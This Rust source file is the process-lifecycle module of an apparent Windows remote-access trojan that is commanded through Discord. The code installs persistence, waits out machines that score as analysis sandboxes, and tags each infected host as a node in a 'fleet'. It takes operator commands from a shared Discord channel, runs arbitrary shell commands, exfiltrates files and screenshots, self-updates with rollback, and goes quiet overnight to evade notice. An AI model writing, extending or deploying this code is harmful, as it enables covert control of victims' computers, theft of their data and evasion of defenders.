//! Process lifecycle: install, single instance, transport loop, worker.
use std::sync::mpsc::{channel, Receiver, Sender};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use crate::cmd;
use crate::json;
use crate::net;
use crate::os;

use super::commands::{handle, known as handle_known};
use super::target;
use super::util::{self, dbg, jitter, local_hour, now, wake_at};
use super::Flags;

pub struct Ctx {
    pub client: Arc<net::discord::Client>,
    pub st: Arc<Mutex<os::state::State>>,
    pub chan: Arc<Mutex<String>>,
}

pub fn install_hook() {
    std::panic::set_hook(Box::new(|info| {
        let mut s = String::from("panic: ");
        if let Some(p) = info.payload().downcast_ref::<&str>() {
            s.push_str(p);
        } else if let Some(p) = info.payload().downcast_ref::<String>() {
            s.push_str(p);
        }
        if let Some(l) = info.location() {
            s.push_str(&format!(" @ {}:{}", l.file(), l.line()));
        }
        let _ = std::fs::create_dir_all(os::state::state_dir());
        let _ = std::fs::write(os::state::state_dir().join("crash.txt"), &s);
        dbg(&s);
    }));
}

fn wait_for_mutex(ms: u64) -> Option<windows::Win32::Foundation::HANDLE> {
    let start = Instant::now();
    loop {
        if let Some((h, exists)) = os::persist::mutex() {
            if !exists {
                return Some(h);
            }
            unsafe {
                let _ = windows::Win32::Foundation::CloseHandle(h);
            }
            if ms == 0 {
                return None;
            }
        }
        if start.elapsed() > Duration::from_millis(ms) {
            return None;
        }
        std::thread::sleep(Duration::from_millis(500));
    }
}

pub fn restart(args: &[&str]) -> ! {
    let t = os::persist::target();
    let p = if t.exists() {
        t
    } else {
        std::env::current_exe().unwrap_or_default()
    };
    let _ = os::persist::relaunch(&p, args);
    std::thread::sleep(Duration::from_millis(300));
    std::process::exit(0)
}

pub fn start(flags: Flags) {
    let takeover = flags.wait;
    let pass: Vec<&str> = [
        if flags.now { Some("--now") } else { None },
        if flags.debug { Some("--debug") } else { None },
    ]
    .into_iter()
    .flatten()
    .collect();

    let inst = os::persist::install();
    util::dbg(&format!(
        "install={:?}",
        inst.as_ref().map(|i| (i.copied, i.registered))
    ));
    let cur = os::persist::module_path();
    if let Some(i) = &inst {
        if !os::persist::same_file(&cur, &i.path)
            && i.path.exists()
            && os::persist::relaunch(&i.path, &pass)
        {
            return;
        }
    }

    let Some(_guard) = wait_for_mutex(if takeover { 20_000 } else { 0 }) else {
        util::dbg("instance already running");
        return;
    };

    let st = Arc::new(Mutex::new(os::state::State::load()));
    {
        let mut s = st.lock().unwrap();
        if s.get("boot").is_none() {
            s.set("boot", &util::now().to_string());
        }
        // death breadcrumb: a clean !exit says so, otherwise a fresh heartbeat
        // without a clean exit means the previous process died (killed or
        // crashed) right after its last command
        let alive = s
            .get("alive_ts")
            .and_then(|v| v.parse::<u64>().ok())
            .unwrap_or(0);
        if s.get("exited").as_deref() == Some("1") {
            s.del("exited");
            s.del("died");
            s.set("last_exit", "clean");
        } else if alive > 0 {
            let ago = util::now().saturating_sub(alive);
            if ago < 900 {
                let last = s.get("last").unwrap_or_else(|| "?".into());
                s.set("died", &format!("after `{last}`, {ago}s heartbeat gap"));
                s.set("last_exit", "unclean");
            }
        }
        s.set("alive_ts", &util::now().to_string());
        s.flush();
    }
    // keep the heartbeat fresh so the next start can tell a kill from a reboot
    {
        let st = st.clone();
        std::thread::spawn(move || loop {
            std::thread::sleep(Duration::from_secs(15));
            let mut s = st.lock().unwrap();
            s.set("alive_ts", &util::now().to_string());
            s.flush();
        });
    }
    if let Ok(c) = std::fs::read_to_string(os::state::state_dir().join("crash.txt")) {
        let mut s = st.lock().unwrap();
        s.set("crash", c.trim());
        s.flush();
        let _ = std::fs::remove_file(os::state::state_dir().join("crash.txt"));
    }

    // honest persistence status for !status
    {
        let mut s = st.lock().unwrap();
        s.set(
            "persist",
            if inst.as_ref().map(|i| i.registered).unwrap_or(false) {
                "ok"
            } else {
                "fail"
            },
        );
    }
    let token = st
        .lock()
        .unwrap()
        .get("token")
        .unwrap_or_else(os::config::token);
    {
        let mut s = st.lock().unwrap();
        if token.is_empty() || token == "--token--" {
            s.set("token_err", "1");
        } else {
            s.del("token_err");
        }
        s.flush();
    }
    let client = Arc::new(net::discord::Client::new(token));
    let chan = Arc::new(Mutex::new(String::new()));

    // a pending update that never checked in: the new image is bad, go back
    {
        let pending = st.lock().unwrap().get("pending").unwrap_or_default();
        let old = os::persist::target().with_extension("old");
        let tries = {
            let mut s = st.lock().unwrap();
            let n = s
                .get("pending_try")
                .and_then(|v| v.parse::<u32>().ok())
                .unwrap_or(0)
                + 1;
            s.set("pending_try", &n.to_string());
            s.flush();
            n
        };
        if pending == "1" && old.exists() && tries >= 2 {
            let t = os::persist::target();
            let bad = t.with_extension("bad");
            let _ = std::fs::remove_file(&bad);
            let _ = std::fs::rename(&t, &bad);
            if std::fs::rename(&old, &t).is_ok() {
                let mut s = st.lock().unwrap();
                s.del("pending");
                s.flush();
                drop(s);
                let c = chan.lock().unwrap().clone();
                if !c.is_empty() {
                    let _ = client.send_text(&c, "update failed to check in, rolled back");
                }
                util::dbg("auto-rollback");
                restart(&["--wait", "--now"]);
            }
        }
    }

    // Analysis hosts get no traffic at all: persistence is already installed,
    // so keep scoring and stay dark until the box stops looking like a lab.
    if !flags.now {
        loop {
            let score = util::sandbox_score();
            if score < 2 {
                std::thread::sleep(Duration::from_millis(util::jitter(45_000)));
                break;
            }
            util::dbg(&format!("held (score {score})"));
            std::thread::sleep(Duration::from_millis(util::jitter(300_000)));
        }
    }

    // channel binding: manual override, then the baked id, then resolve/create.
    // One channel serves the whole fleet; addressing is done by selector.
    let mut guild = st
        .lock()
        .unwrap()
        .get("guild")
        .unwrap_or_else(os::config::guild);
    let node = {
        let mut s = st.lock().unwrap();
        match s.get("node") {
            Some(n) => n,
            None => {
                // stable 4-hex device id; the name derives from it, not the reverse
                let n = format!("{:04x}", util::rand_u32() & 0xffff);
                s.set("node", &n);
                s.flush();
                n
            }
        }
    };
    let mut name = st.lock().unwrap().get("name").unwrap_or_default();
    if name.is_empty() {
        let n = format!("{}-{node}", util::host_name());
        st.lock().unwrap().set("name", &n);
        st.lock().unwrap().flush();
        name = n;
    }
    let mut have = String::new();
    let mut how = "";
    let manual = {
        let s = st.lock().unwrap();
        if s.get("chan_how").as_deref() == Some("manual") {
            s.get("chan")
        } else {
            None
        }
    };
    let cand = manual.clone().unwrap_or_else(os::config::channel);
    let mut bind_err = String::new();
    if cand.is_empty() || !cand.chars().all(|c| c.is_ascii_digit()) {
        bind_err = "no usable baked channel id".into();
    } else {
        match client.call("GET", &format!("/channels/{cand}"), None, 65536) {
            Some(r) if r.status == 200 => {
                have = cand.clone();
                how = if manual.is_some() { "manual" } else { "baked" };
            }
            Some(r) => {
                bind_err = format!(
                    "{} channel {cand} HTTP {}",
                    if manual.is_some() { "pinned" } else { "baked" },
                    r.status
                )
            }
            None => bind_err = format!("channel {cand} unreachable"),
        }
    }
    if have.is_empty() {
        if manual.is_some() {
            // a pinned channel that no longer exists must not stay pinned
            let mut s = st.lock().unwrap();
            s.del("chan");
            s.del("chan_how");
            s.flush();
        }
        // no channel creation: stay aimed at the configured id and retry in
        // the background. The gateway still receives from every guild
        // channel, so the operator can !set chan from anywhere.
        util::dbg(&format!("channel unusable ({bind_err}), staying unbound"));
        if guild.is_empty() || !guild.chars().all(|c| c.is_ascii_digit()) {
            if let Some(r) = client.call("GET", "/users/@me/guilds", None, 256 * 1024) {
                let body = String::from_utf8_lossy(&r.body).into_owned();
                if let Some(id) = json::objects(&body)
                    .first()
                    .and_then(|o| json::str_field(o, "id"))
                {
                    guild = id;
                }
            }
            let mut s = st.lock().unwrap();
            if !guild.is_empty() && guild.chars().all(|c| c.is_ascii_digit()) {
                s.set("guild", &guild);
                s.del("guild_err");
            } else {
                s.set("guild_err", "1");
            }
            s.flush();
        }
    }
    {
        let mut s = st.lock().unwrap();
        s.set("name", &name);
        s.set("chan", &have);
        s.set("chan_how", how);
        if how == "baked" || how == "manual" {
            s.del("chan_err");
        } else if !bind_err.is_empty() {
            s.set("chan_err", &bind_err);
        }
        s.flush();
    }
    *chan.lock().unwrap() = have.clone();
    if have.is_empty() {
        // one message where a system channel exists, then stay quiet
        if let Some(r) = client.call("GET", &format!("/guilds/{guild}"), None, 65536) {
            let body = String::from_utf8_lossy(&r.body).into_owned();
            if let Some(sys) = json::str_field(&body, "system_channel_id") {
                let _ = client.send_text(
                    &sys,
                    &format!(
                        "**{}**\n> unbound: {bind_err}\n-# staying off the lane; fix it or `!set chan <id>`",
                        util::host_name()
                    ),
                );
            }
        }
    }
    // background rebind of the same id, no creation
    {
        let client = client.clone();
        let st = st.clone();
        let chan = chan.clone();
        let secs = std::env::var("REBIND_SECS")
            .ok()
            .and_then(|v| v.parse::<u64>().ok())
            .unwrap_or(300);
        std::thread::spawn(move || loop {
            std::thread::sleep(Duration::from_secs(secs));
            if !chan.lock().unwrap().is_empty() {
                continue;
            }
            let (cand, how) = {
                let s = st.lock().unwrap();
                match s.get("chan_how").as_deref() {
                    Some("manual") => (s.get("chan").unwrap_or_default(), "manual"),
                    _ => (os::config::channel(), "baked"),
                }
            };
            if cand.is_empty() {
                continue;
            }
            if let Some(r) = client.call("GET", &format!("/channels/{cand}"), None, 65536) {
                if r.status == 200 {
                    *chan.lock().unwrap() = cand.clone();
                    let mut s = st.lock().unwrap();
                    s.set("chan", &cand);
                    s.set("chan_how", how);
                    s.del("chan_err");
                    s.flush();
                    drop(s);
                    let _ = client.send_text(
                        &cand,
                        &format!("**{}**\n> channel reached ({how})", util::host_name()),
                    );
                }
            }
        });
    }

    // quiet startup: no beacon, only pending-update bookkeeping
    {
        // a previous update is only trusted after a successful check-in
        let pending = st.lock().unwrap().get("pending").unwrap_or_default();
        if pending == "1" {
            let _ = std::fs::remove_file(os::persist::target().with_extension("old"));
            let mut s = st.lock().unwrap();
            s.del("pending");
            s.del("pending_try");
            s.flush();
        }
    }

    let own = Arc::new(Mutex::new(String::new()));

    let last_active = Arc::new(Mutex::new(Instant::now() - Duration::from_secs(3600)));

    let (ntx, nrx): (Sender<json::Msg>, Receiver<json::Msg>) = channel();
    {
        let client = client.clone();
        let st = st.clone();
        let chan = chan.clone();
        let own = own.clone();
        let last_active = last_active.clone();
        std::thread::spawn(move || net_loop(client, st, chan, own, last_active, ntx, flags.now));
    }

    let (wtx, wrx): (Sender<json::Msg>, Receiver<json::Msg>) = channel();
    {
        let ctx = Ctx {
            client: client.clone(),
            st: st.clone(),
            chan: chan.clone(),
        };
        std::thread::spawn(move || worker_loop(ctx, wrx));
    }

    // dispatcher: keep it fast so !kill is processed while a command runs

    for mut m in nrx {
        let own_id = own.lock().unwrap().clone();
        let is_self = !own_id.is_empty() && m.author == own_id;
        // our own replies never start with '!', so bot-posted '!' lines are
        // commands: a token holder (or a lost user account) can still drive us
        // our own answer cards are not commands; a bare typed line is
        let t = m.content.trim_start();
        let card = t.starts_with("**") || t.starts_with("-#") || m.content.contains("```");
        if is_self && !t.starts_with('!') && card {
            continue;
        }
        // selectors gate everything, so any channel in the guild is listened to
        // (the shared channel normally, a per-host fallback channel if one was
        // created); empty ids fall back to our own channel
        let mchan = if m.chan.is_empty() {
            chan.lock().unwrap().clone()
        } else {
            m.chan.clone()
        };

        // drop leading mentions so "@bot !cmd" works (Discord also delivers the
        // content of mentioning messages when the privileged intent is off)
        let mut raw = m.content.trim().to_string();
        loop {
            let t = raw.trim_start();
            if !t.starts_with('<') {
                raw = t.to_string();
                break;
            }
            let Some(end) = t.find('>') else {
                raw = t.to_string();
                break;
            };
            let inner = &t[1..end];
            if inner.starts_with('@') || inner.starts_with('#') {
                raw = t[end + 1..].to_string();
            } else {
                raw = t.to_string();
                break;
            }
        }
        let text = raw.trim().to_string();
        let explicit_cmd = text.starts_with('!');
        // identity and focus (15 idle minutes)
        let (me, focus, groups) = {
            let s = st.lock().unwrap();
            let me = target::Me {
                node: s.get("node").unwrap_or_default(),
                tag: s.get("tag").unwrap_or_default(),
                host: util::host_name().to_ascii_lowercase(),
                user: cmd::user_name().to_ascii_lowercase(),
            };
            let focus = s.get("focus").filter(|_| {
                s.get("focus_ts")
                    .and_then(|v| v.parse::<u64>().ok())
                    .map(|t| util::now().saturating_sub(t) < 900)
                    .unwrap_or(false)
            });
            (me, focus, s.prefixed("grp_"))
        };
        if !explicit_cmd && focus.is_none() {
            continue; // plain chat only matters under focus
        }
        let mut targets: Option<String> = None;
        let mut body = String::new();
        let mut focus_only = false;
        let mut dry = false;
        let (token, after) = text.split_once(' ').unwrap_or((text.as_str(), ""));
        if token == "!on" {
            let a = after.trim();
            if a.is_empty() {
                continue;
            }
            let (t, rest) = a.split_once(' ').unwrap_or((a, ""));
            targets = Some(t.to_string());
            let rest = rest.trim();
            if rest.is_empty() {
                focus_only = true;
            } else if rest == "--dry" || rest.starts_with("--dry ") {
                dry = true;
                body = rest.trim_start_matches("--dry").trim().to_string();
            } else {
                body = rest.to_string();
            }
        } else if token == "!all" || token == "!sel" || token == "!host" {
            // legacy selectors, kept for one version
            let clean = |v: &str| {
                v.trim()
                    .trim_matches(|c| matches!(c, '<' | '>' | '`' | '"' | '\''))
                    .to_string()
            };
            let (arg, rest) = after.split_once(' ').unwrap_or((after, ""));
            targets = Some(if token == "!host" {
                format!("*{}*", clean(arg))
            } else {
                clean(arg)
            });
            body = rest.trim().to_string();
        } else {
            body = text.clone();
        }
        if body.is_empty() && targets.is_none() {
            continue;
        }
        let (name, bare) = if focus_only {
            ("on".to_string(), false)
        } else if let Some(rest) = body.strip_prefix('!') {
            (rest.split(' ').next().unwrap_or("").to_string(), false)
        } else {
            let first = body.split(' ').next().unwrap_or("");
            if handle_known(first) {
                (first.to_string(), false)
            } else {
                ("run".to_string(), true)
            }
        };
        let resolved = match (&targets, &focus) {
            (Some(t), _) => target::resolve(t, &me, &groups),
            (None, Some(f)) => target::resolve(f, &me, &groups),
            (None, None) => None,
        };
        if let Some(t) = &targets {
            let mut s = st.lock().unwrap();
            s.set("grp_last", t);
            s.flush();
        }
        // fleet commands answer everywhere, local ones only where addressed,
        // target commands fall back to self when nothing is selected
        let fleet = matches!(
            name.as_str(),
            "agents" | "a" | "group" | "tag" | "log" | "inspect" | "off" | "ls" | "id"
        );
        let (hit, pos) = if fleet || (targets.is_none() && focus.is_none()) {
            (true, None)
        } else {
            match resolved {
                Some(h) => (true, Some(h)),
                None => (false, None),
            }
        };
        if !hit {
            continue;
        }
        // destructive fan-out needs the bang
        let destructive = matches!(
            name.as_str(),
            "exit" | "kill" | "sleep" | "wake" | "rollback"
        ) || (name == "set"
            && matches!(
                body.split_whitespace().nth(1).unwrap_or(""),
                "token" | "chan" | "guild"
            ));
        if let Some(h) = &pos {
            if h.plain_all && destructive {
                let c = if m.chan.is_empty() {
                    chan.lock().unwrap().clone()
                } else {
                    m.chan.clone()
                };
                let clean = body.trim_end().trim_end_matches("all!").trim_end();
                let _ = client.send_reply(
                    &c,
                    &m.id,
                    &format!(
                        "**{}**\n> err: all is a fan-out — send `!on all! {clean}`",
                        util::host_name()
                    ),
                );
                continue;
            }
        }
        if focus_only {
            let t = targets.unwrap_or_default();
            {
                let mut s = st.lock().unwrap();
                s.set("focus", &t);
                s.set("focus_ts", &util::now().to_string());
                s.flush();
            }
            let c = if m.chan.is_empty() {
                chan.lock().unwrap().clone()
            } else {
                m.chan.clone()
            };
            let _ = client.send_reply(
                &c,
                &m.id,
                &format!("**{}**\nfocus: `{t}`", util::host_name()),
            );
            continue;
        }
        if dry {
            let c = if m.chan.is_empty() {
                chan.lock().unwrap().clone()
            } else {
                m.chan.clone()
            };
            let span = match &pos {
                Some(h) if h.total > 1 => format!(" · {}/{}", h.index, h.total),
                _ => String::new(),
            };
            let _ = client.send_reply(
                &c,
                &m.id,
                &format!(
                    "**{}@{}{span}**\ntarget, not executed",
                    me.node,
                    util::host_name()
                ),
            );
            continue;
        }
        let cmd = if bare { format!("!run {body}") } else { body };
        m.pos = pos.as_ref().map(|h| (h.index, h.total));
        *last_active.lock().unwrap() = Instant::now();

        let reply_to = mchan.clone();
        let allowed = is_self || {
            let s = st.lock().unwrap();
            let list = s.get("allow").unwrap_or_default();
            list.is_empty() || list.split(',').any(|x| x.trim() == m.author)
        };
        if !allowed {
            let c = reply_to.clone();
            if !c.is_empty() {
                let s = st.lock().unwrap();
                let ts = s
                    .get("deny_ts")
                    .and_then(|v| v.parse::<u64>().ok())
                    .unwrap_or(0);
                drop(s);
                if util::now().saturating_sub(ts) > 60 {
                    st.lock().unwrap().set("deny_ts", &util::now().to_string());
                    let _ = client.edit_text(
                        &c,
                        &m.id,
                        &format!(
                            "**{}**\n> denied — `!allow {}`",
                            util::host_name(),
                            m.author
                        ),
                    );
                }
            }
            continue;
        }
        *last_active.lock().unwrap() = Instant::now();

        let name = cmd.trim_start_matches('!').split(' ').next().unwrap_or("");
        match name {
            "kill" => {
                let hit = cmd::kill_running();
                let c = reply_to.clone();
                let _ = client.send_reply(
                    &c,
                    &m.id,
                    &format!(
                        "**{}**\n{}\n-# via builtin · {}",
                        util::host_name(),
                        if hit { "killed" } else { "nothing running" },
                        util::hhmm()
                    ),
                );
            }
            "sleep" => {
                let secs = cmd
                    .trim_start_matches("!sleep")
                    .trim()
                    .parse::<u64>()
                    .unwrap_or(300)
                    .min(86400 * 7);
                st.lock()
                    .unwrap()
                    .set("sleep_until", &(util::now() + secs).to_string());
                st.lock().unwrap().flush();
                let c = reply_to.clone();
                let _ = client.send_reply(
                    &c,
                    &m.id,
                    &format!(
                        "**{}**\nsleeping {secs}s\n-# via builtin · {}",
                        util::host_name(),
                        util::hhmm()
                    ),
                );
            }
            "wake" => {
                st.lock().unwrap().del("sleep_until");
                st.lock().unwrap().flush();
                let c = reply_to.clone();
                let _ = client.send_reply(
                    &c,
                    &m.id,
                    &format!(
                        "**{}**\nwoken\n-# via builtin · {}",
                        util::host_name(),
                        util::hhmm()
                    ),
                );
            }
            _ => {
                // the worker sees the selector-stripped command, not the raw line
                m.content = cmd;
                if wtx.send(m).is_err() {
                    break;
                }
            }
        }
    }
}

fn net_loop(
    client: Arc<net::discord::Client>,
    st: Arc<Mutex<os::state::State>>,
    chan: Arc<Mutex<String>>,
    own: Arc<Mutex<String>>,
    last_active: Arc<Mutex<Instant>>,
    tx: Sender<json::Msg>,
    force: bool,
) {
    let mut sess = net::gateway::Session {
        seq: 0,
        sid: String::new(),
        own: String::new(),
    };
    let mut failures = 0u32;
    let mut gateway_up = true;

    loop {
        // parked by !sleep: hold the connection closed until the deadline
        loop {
            let wake = st
                .lock()
                .unwrap()
                .get("sleep_until")
                .and_then(|v| v.parse::<u64>().ok())
                .unwrap_or(0);
            let left = wake.saturating_sub(now());
            if left == 0 {
                break;
            }
            std::thread::sleep(Duration::from_secs(left.clamp(1, 60)));
        }
        if gateway_up {
            // quiesce overnight: 01:00-07:00 local, unless recently active
            let idle = last_active.lock().unwrap().elapsed() > Duration::from_secs(1200);
            let sleeping = st
                .lock()
                .unwrap()
                .get("sleep_until")
                .and_then(|v| v.parse::<u64>().ok())
                .map(|w| now() < w)
                .unwrap_or(false);
            if sleeping || (!force && (1..7).contains(&local_hour()) && idle) {
                let until = wake_at(7);
                let wait = if sleeping {
                    300
                } else {
                    until.saturating_sub(now()).min(8 * 3600)
                };
                std::thread::sleep(Duration::from_secs(wait.max(1)));
                continue;
            }
            let quiet = || {
                let sleep = st
                    .lock()
                    .unwrap()
                    .get("sleep_until")
                    .and_then(|v| v.parse::<u64>().ok())
                    .map(|w| now() < w)
                    .unwrap_or(false);
                let idle = last_active.lock().unwrap().elapsed() > Duration::from_secs(1200);
                sleep || (!force && (1..7).contains(&local_hour()) && idle)
            };
            let mut cursor = st
                .lock()
                .unwrap()
                .get("cursor")
                .unwrap_or_else(|| "0".into());
            let end = net::gateway::run(&client.token, &mut sess, &tx, &quiet, &mut cursor, &own);
            st.lock().unwrap().set("cursor", &cursor);
            st.lock().unwrap().flush();
            {
                let mut o = own.lock().unwrap();
                if o.is_empty() && !sess.own.is_empty() {
                    *o = sess.own.clone();
                }
                if !o.is_empty() {
                    st.lock().unwrap().del("auth");
                }
            }
            match end {
                net::gateway::End::Quiesce => failures = 0,
                net::gateway::End::Retry => {
                    failures += 1;
                    net::gateway::glog(&format!("end retry ({failures})"));
                    let backoff = [2u64, 5, 15, 30][(failures as usize - 1).min(3)];
                    if failures >= 3 {
                        // a resume id that keeps failing is stale: start clean
                        sess.sid.clear();
                        sess.seq = 0;
                        net::gateway::glog("session reset after repeated retries");
                    }
                    std::thread::sleep(Duration::from_secs(backoff));
                    if failures >= 3 {
                        gateway_up = false;
                        failures = 0;
                    }
                }
                net::gateway::End::Fatal(code) => {
                    net::gateway::glog(&format!("end fatal close {code}"));
                    st.lock().unwrap().set("auth", &code.to_string());
                    st.lock().unwrap().flush();
                    let wait = jitter(300_000);
                    std::thread::sleep(Duration::from_millis(wait));
                }
            }
        } else {
            // slow REST fallback for 30 minutes, then try the gateway again
            let until = Instant::now() + Duration::from_secs(1800);
            while Instant::now() < until {
                let c = chan.lock().unwrap().clone();
                if c.is_empty() {
                    std::thread::sleep(Duration::from_secs(30));
                    continue;
                }
                let cursor = st
                    .lock()
                    .unwrap()
                    .get("cursor")
                    .unwrap_or_else(|| "0".into());
                for m in client.messages(&c, &cursor) {
                    st.lock().unwrap().set("cursor", &m.id);
                    st.lock().unwrap().flush();
                    let _ = tx.send(m);
                }
                std::thread::sleep(Duration::from_secs(jitter(900)));
            }
            gateway_up = true;
        }
    }
}
fn worker_loop(ctx: Ctx, rx: Receiver<json::Msg>) {
    for m in rx {
        let cmd = m.content.trim().to_string();
        // breadcrumb: if the process dies mid-command the next start says which
        {
            let mut s = ctx.st.lock().unwrap();
            s.set("last", &cmd);
            s.set("last_ts", &util::now().to_string());
            s.flush();
        }
        let out = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            handle(&ctx, &cmd, &m.files, &m.id)
        }))
        .unwrap_or_else(|_| cmd::Out {
            text: "panic: command aborted".into(),
            level: cmd::Level::Error,
            ..Default::default()
        });
        let chan = if m.chan.is_empty() {
            ctx.chan.lock().unwrap().clone()
        } else {
            m.chan.clone()
        };
        if chan.is_empty() || out.skip {
            continue;
        }
        // one shared channel: host line, then the answer, every chunk complete
        std::thread::sleep(Duration::from_millis((util::rand_u32() % 1500) as u64));
        let (node, host) = {
            let mut s = ctx.st.lock().unwrap();
            s.set("seen", &util::now().to_string());
            s.flush();
            (s.get("node").unwrap_or_default(), util::host_name())
        };
        let span = match m.pos {
            Some((i, n)) if n > 1 => format!(" · {i}/{n}"),
            _ => String::new(),
        };
        let head = format!("**{node}@{host}{span}**");
        let mut text = out.text.clone();
        let had_files = !out.files.is_empty();
        if out.quiet {
            text = match out.status {
                Some(c) => format!("[exit {c}]"),
                None => "ok".into(),
            };
        } else if !out.full {
            let lines: Vec<&str> = text.lines().collect();
            if lines.len() > 30 {
                let extra = lines.len() - 30;
                text = format!(
                    "… (+{extra} lines, --full)\n{}",
                    lines[lines.len() - 30..].join("\n")
                );
            }
        }
        if text.is_empty() && !had_files {
            text = "ok".into();
        }
        let caption = if text.is_empty() {
            head.clone()
        } else {
            format!("{head}\n{text}")
        };
        for (name, bytes) in out.files {
            let len = bytes.len();
            if ctx
                .client
                .send_file(&chan, &name, &bytes, &caption)
                .is_none()
            {
                // never fail silently: an oversized or rejected upload is visible
                let _ = ctx.client.send_reply(
                    &chan,
                    &m.id,
                    &format!(
                        "**{node}@{host}**\n> err: upload failed ({len} B)\n-# try `!screenshot` without full, or `!get` a smaller file"
                    ),
                );
            }
            std::thread::sleep(Duration::from_millis(400));
        }
        // files with no text went out as attachments already
        if text.is_empty() {
            continue;
        }
        let sub = if out.via.is_empty() {
            format!("-# {}", util::hhmm())
        } else {
            format!("-# via {} · {}", out.via, util::hhmm())
        };
        if text.len() > 9000 {
            let _ = ctx
                .client
                .send_file(&chan, "out.txt", out.text.as_bytes(), &head);
            continue;
        }
        // each chunk is headed, fenced and footed on its own so no chunk is
        // a bare fragment of a code block cut in half
        let pieces = split_chat(&text, 1700);
        let last = pieces.len() - 1;
        for (i, piece) in pieces.iter().enumerate() {
            let mut body = if out.code {
                format!("```text\n{}\n```", piece.trim_end())
            } else {
                piece.clone()
            };
            if i == last && !out.hint.is_empty() {
                body.push_str(&format!("\n> {}", out.hint));
            }
            let msg = format!("{head}\n{body}\n{sub}");
            // only the head references the command; continuations stand alone
            let _ = if i == 0 {
                ctx.client.send_reply(&chan, &m.id, &msg)
            } else {
                ctx.client.send_text(&chan, &msg)
            };
            std::thread::sleep(Duration::from_millis(350));
        }
        let line = format!(
            "{} {}\n",
            util::hhmm(),
            text.lines()
                .next()
                .unwrap_or("")
                .chars()
                .take(160)
                .collect::<String>()
        );
        let path = crate::os::state::state_dir().join("log.txt");
        let old = std::fs::read_to_string(&path).unwrap_or_default();
        let mut lines: Vec<&str> = old.lines().collect();
        lines.push(line.trim_end());
        let keep = lines.len().saturating_sub(20);
        let _ = std::fs::write(&path, lines[keep..].join("\n") + "\n");
    }
}

/// Split for chat messages: prefer line breaks, hard-cut only a single line
/// longer than `n`, never inside a UTF-8 character.
pub(crate) fn split_chat(s: &str, n: usize) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    for line in s.split_inclusive('\n') {
        if cur.len() + line.len() > n && !cur.is_empty() {
            out.push(std::mem::take(&mut cur));
        }
        if line.len() > n {
            let mut rest = line;
            while rest.len() > n {
                let cut = rest
                    .char_indices()
                    .take_while(|(i, _)| *i <= n)
                    .last()
                    .map(|(i, _)| i)
                    .unwrap_or(n);
                let (a, b) = rest.split_at(cut);
                out.push(a.to_string());
                rest = b;
            }
            cur.push_str(rest);
        } else {
            cur.push_str(line);
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    if out.is_empty() {
        out.push(String::new());
    }
    out
}
